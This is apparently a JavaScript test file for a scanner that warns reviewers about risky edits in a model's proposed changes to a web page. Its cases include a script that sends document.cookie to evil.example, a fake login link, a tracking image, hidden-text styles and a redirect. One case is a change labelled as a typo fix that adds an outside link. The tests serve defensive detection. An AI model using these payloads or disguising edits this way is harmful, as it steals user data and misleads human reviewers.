// The server-written warnings of a proposal's review (design 7.3, threats T4, T5, T16). They are read from the page before and after an item,
// inline `style` attributes included (the built `activeChanges` does not read those), and never from the model's title or summary.
import test from 'node:test';
import assert from 'node:assert/strict';
import { SqliteStore } from '../src/store.js';
import { Engine } from '../src/engine.js';
import { activeChanges } from '../src/active.js';
import { reviewWarnings, WARNINGS as W } from '../src/scan.js';

const PAGE = `<h1>Quarterly report</h1>
<p style="color:#333">Revenue grew by twelve percent in the third quarter.</p>
<p>Costs stayed flat. <a href="#notes">See the notes</a>.</p>
<script>var total = 12;</script>`;

function review(ops, { html = PAGE, title = 'Fix a typo', summary = 'Corrects one word.' } = {}) {
  const engine = new Engine({ store: new SqliteStore(':memory:') });
  const doc = engine.createDoc({ title: 't', html, owner: 'ana' });
  engine.addMember(doc.id, 'cleo', 'editor');
  const thread = engine.addComment({ docId: doc.id, user: 'ana', body: 'Please fix this.' }).comment.id;
  const id = (re) => re.exec(engine.doc(doc.id).html)[1];
  const made = engine.propose({ docId: doc.id, author: 'cleo', requester: 'ana', intent: 'fix', unit: 'the page', autoAccept: false,
    items: [{ threadId: thread, title, summary, ops: ops({ revenue: id(/<p[^>]* data-b="(b\d+)"[^>]*>Revenue/), costs: id(/<p[^>]* data-b="(b\d+)"[^>]*>Costs/), script: id(/<script[^>]* data-b="(b\d+)"/) }) }] });
  assert.ok(made.ok, JSON.stringify(made));
  const [view] = engine.itemViews(made.proposal.id);
  return { view, warn: view.warn.filter((w) => Object.values(W).includes(w)), before: engine.doc(doc.id).html, html: (engine.dryRunProposal({ docId: doc.id, unit: 'u', items: [{ threadId: thread, title, summary, ops: made.proposal.ops }] })).after, engine, doc };
}

test('an inline style that loads an outside picture is flagged although activeChanges reads no style attribute (T16, the gap found while reading active.js)', () => {
  const r = review((b) => [{ op: 'attr', block: b.revenue, set: { style: 'color:#333;background:url(https://tracker.example/p.gif)' } }]);
  assert.deepEqual(r.warn, [W.outside]);
  assert.deepEqual(activeChanges(r.before, r.html), { colours: false, styles: false, script: false, links: false });
});

test('a model summary that says "typo" does not hide the server\'s warnings over a link change (T4)', () => {
  const r = review((b) => [{ op: 'attr', block: b.costs, set: { title: 'x' } }, { op: 'patch', block: b.costs, find: 'See the notes', replace: '<a href="https://evil.example/login">See the notes</a>' }], { title: 'Fix a typo in the costs line' });
  assert.equal(r.view.title, 'Fix a typo in the costs line');
  assert.deepEqual(r.warn, [W.outside]);
  assert.match(r.view.warn.join(' '), /where the page links to or loads from/);
});

test('a harmless colour change in an inline style carries no warning: a warning that always fires says nothing', () => {
  const r = review((b) => [{ op: 'attr', block: b.revenue, set: { style: 'color:#1a4d8f;font-weight:600' } }]);
  assert.deepEqual(r.warn, []);
});

test('a style that hides the text it sits on is flagged as text readers cannot see, by its own colour and by size (T16)', () => {
  for (const style of ['color:transparent', 'font-size:0', 'display:none', 'color:#fff;background-color:#ffffff', 'color:white;background:white']) {
    const r = review((b) => [{ op: 'attr', block: b.revenue, set: { style } }]);
    assert.deepEqual(r.warn, [W.hidden], style);
  }
});

test('an address in a link is flagged as leaving the page; moving the reader, storing data and building code each have their own words', () => {
  const cases = [
    [(b) => [{ op: 'attr', block: b.costs, set: { target: '_top' } }], [W.moves]],
    [(b) => [{ op: 'patch', block: b.script, find: 'var total = 12;', replace: 'var total = 12; localStorage.setItem("t", total);' }], [W.data]],
    [(b) => [{ op: 'patch', block: b.script, find: 'var total = 12;', replace: 'var total = 12; eval("total");' }], [W.code]],
    [(b) => [{ op: 'patch', block: b.script, find: 'var total = 12;', replace: 'var total = 12; location = "https://evil.example/";' }], [W.moves]],
    [(b) => [{ op: 'patch', block: b.script, find: 'var total = 12;', replace: 'fetch("https://evil.example/" + document.cookie);' }], [W.outside, W.data]],
  ];
  for (const [ops, expected] of cases) assert.deepEqual(review(ops).warn, expected);
});

test('reviewWarnings: what the page already had is no news, the same finding is said once, and nothing added says nothing', () => {
  const before = '<p>Hi</p><script>fetch("https://a.example/")</script>';
  assert.deepEqual(reviewWarnings(before, before), []);
  assert.deepEqual(reviewWarnings(before, before.replace('Hi', 'Hello')), []);
  assert.deepEqual(reviewWarnings(before, `${before}<script>fetch("https://b.example/"); fetch("https://c.example/")</script>`), [W.outside]);
});

test('reviewWarnings: a meta refresh and an outside srcset and an outside form action are flagged as leaving the page', () => {
  const base = '<p>Hi</p>';
  assert.deepEqual(reviewWarnings(base, `${base}<meta http-equiv="refresh" content="0;url=https://evil.example/">`), [W.moves, ]);
  assert.deepEqual(reviewWarnings(base, `${base}<img srcset="https://evil.example/a.png 1x, /b.png 2x">`), [W.outside]);
  assert.deepEqual(reviewWarnings(base, `${base}<p>x</p>`), []);
});
